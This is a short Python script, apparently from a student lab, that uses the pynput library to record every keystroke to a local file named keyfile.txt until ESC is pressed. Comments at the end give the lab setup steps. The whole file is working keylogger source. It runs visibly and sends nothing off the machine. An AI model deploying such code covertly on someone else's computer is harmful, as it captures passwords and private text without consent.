from pynput import keyboard

def on_press(key):
    try:
        char = str(key.char)
        if char is not None:
            log_key(char)
    except AttributeError:
        key_name = str(key).split('.')[-1]
        log_key(f"[{key_name}]")

def log_key(text):
    with open("keyfile.txt", "a") as f:
        f.write(text)
        
def on_release(key):
    if key == keyboard.Key.esc:
        print("Keylogger stopped. Check keyfile.txt for the logged keys.")
        return False  # Stop listener
    
if __name__ == "__main__":
    print("Keylogger started. Press ESC to stop.")
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
            listener.join()
            
            
# Process : Keylogger
# 1. cd Documents 2. cd LabFinal 3. python3 -m venv venv 4. python3 -m venv venv 5. source venv/bin/activate 
# 6.nano Keylogger.py 7. python3 Keylogger.py 
# then type some keys and press ESC to stop the keylogger. Check keyfile.txt for the logged keys.



       
